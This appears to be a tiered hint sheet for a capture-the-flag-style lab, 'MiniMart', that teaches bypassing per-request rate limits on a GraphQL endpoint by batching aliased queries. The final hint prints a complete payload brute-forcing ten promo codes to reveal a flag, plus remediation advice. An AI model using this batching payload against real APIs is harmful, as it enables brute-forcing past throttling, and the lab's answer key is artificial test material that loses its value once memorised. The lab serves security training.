## L0

HTTP-level rate limiting counts incoming HTTP requests rather than GraphQL operations or resolver invocations inside a query document. When a GraphQL endpoint allows unrestricted field aliasing, an attacker can batch dozens of lookups into a single HTTP request and bypass per-request throttling. See OWASP API Security Top 10: API4 Unrestricted Resource Consumption.

## L1

Sign in as `alice` / `alice123`, then open **Loyalty API** in the MiniMart navigation bar to inspect the GraphQL console and the `3`-request HTTP limit on `POST /api/graphql`.

## L2

Notice that sending `checkPromo(code: "VIP-10")` one HTTP request at a time will trigger `HTTP 429` after 3 requests—well before you can check all 10 candidate codes (`VIP-10` through `VIP-19`). Consider how GraphQL aliases (`aliasName: checkPromo(...)`) let you execute multiple lookups in one HTTP body.

## L3

Technique: GraphQL allows assigning distinct aliases to the same query field inside a single selection set, such as `c10: checkPromo(code: "VIP-10") { valid tier message }` and `c11: checkPromo(code: "VIP-11") { valid tier message }`. Because `POST /api/graphql` counts HTTP requests instead of resolver calls or aliases, batching all 10 candidates (`VIP-10`..`VIP-19`) in one request bypasses the limiter. Reference: OWASP API4 Unrestricted Resource Consumption.

## L4

Sign in as `alice` / `alice123`, then send a single `POST /api/graphql` request containing all 10 aliases `c10` through `c19`:

```graphql
{
  c10: checkPromo(code: "VIP-10") {
    valid
    tier
    message
    rewardToken
  }
  c11: checkPromo(code: "VIP-11") {
    valid
    tier
    message
    rewardToken
  }
  c12: checkPromo(code: "VIP-12") {
    valid
    tier
    message
    rewardToken
  }
  c13: checkPromo(code: "VIP-13") {
    valid
    tier
    message
    rewardToken
  }
  c14: checkPromo(code: "VIP-14") {
    valid
    tier
    message
    rewardToken
  }
  c15: checkPromo(code: "VIP-15") {
    valid
    tier
    message
    rewardToken
  }
  c16: checkPromo(code: "VIP-16") {
    valid
    tier
    message
    rewardToken
  }
  c17: checkPromo(code: "VIP-17") {
    valid
    tier
    message
    rewardToken
  }
  c18: checkPromo(code: "VIP-18") {
    valid
    tier
    message
    rewardToken
  }
  c19: checkPromo(code: "VIP-19") {
    valid
    tier
    message
    rewardToken
  }
}
```

The matching alias returns `valid: true`, `tier: "vip-platinum"`, and your tenant flag in `rewardToken`. Remediation: enforce GraphQL query complexity/cost budgets, cap alias counts per request, and meter rate limits per resolver execution rather than per HTTP call.
